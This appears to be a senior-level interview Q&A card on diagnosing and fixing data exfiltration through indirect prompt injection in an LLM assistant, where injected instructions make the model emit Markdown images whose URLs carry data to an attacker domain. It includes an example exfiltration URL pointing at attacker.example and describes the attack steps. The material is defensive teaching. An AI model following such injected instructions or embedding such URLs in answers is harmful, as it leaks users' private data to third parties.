---
title: "An AI assistant's answers contain Markdown images pointing to an unknown domain: what's happening and how do you handle it?"
level: senior
access: pro
order: 90
tags: [prompt-injection, exfiltration, csp, rag, incident]
posts: [prompt-injection-va-bao-mat-ung-dung-llm]
related: [prompt-injection-what-and-why, llm-tool-calling-least-privilege]
---

## Short answer

Almost certainly **data exfiltration via indirect prompt injection**: a document or web page the model read contains instructions telling it to **append data to an image URL** (`![](https://attacker.example/p?d=...)`). **The browser loads the image automatically**, and the data has left, **no tool needed**. Immediately: remove the source, block the domain, disable image rendering; fix the root with **CSP `img-src`**, **an allowlist-based Markdown filter**, and **RAG permission filtering**.

## 1. How do you diagnose it?

- Find **what affected answers share**: the same RAG document, web page or email.
- **Decode the URL parameters** (usually base64) to see what leaked.
- **Proxy logs**: GET requests from users' browsers to that domain.

## 2. What do you do in the first 15 minutes?

1. **Remove the document** from the index, **block the domain** at the proxy.
2. **Disable Markdown image rendering** (or allow only internal domains).
3. **Report a security incident** per process and **preserve logs** as evidence.

## 3. What's the root fix?

- **CSP `img-src 'self'`** (plus your CDN domains); strip or replace non-allowlisted links **before rendering**.
- **Vet document sources** before indexing; user-uploaded PDFs are **untrusted content**.
- **Filter RAG by the asker's permissions** before building the context: even if fooled, only what the asker may see can leak.
- **Indirect-injection tests** in CI.

## 4. What are the three conditions for a leak?

| Condition | Here |
|---|---|
| Private data in the context | RAG results, chat history |
| Untrusted content | A document/page with malicious instructions |
| An exfiltration channel | A Markdown image URL the browser fetches |

Cut **any one** of the three and it's blocked; the image channel is the cheapest to cut.

## Summary

- Indirect prompt injection + image URL = data leaving on its own.
- Remove the source, block the domain, disable image rendering first.
- CSP `img-src`, Markdown allowlist, RAG permission filtering.
- Cut one of the three: private data, untrusted content, outbound channel.

## Follow-up questions

- **Does plain-text-only display remove the risk?** It removes the image channel; clickable links and outbound tools remain.
- **Is telling the model "never insert external images" enough?** No: injected instructions can win; block it at the rendering layer.
- **Trap:** "No network tools means no data leak." The browser fetching the image is the channel.

::::deep[Why Markdown filtering must run server-side]
Client-side sanitising before render is still needed, but if answers are stored and shown elsewhere (summary emails, mobile apps, PDF exports), every surface has to filter again. Filtering once on the server before storing and returning (allowlisted image domains, unknown links removed or turned into text), plus browser CSP as a second layer, covers every place the answer appears.
::::
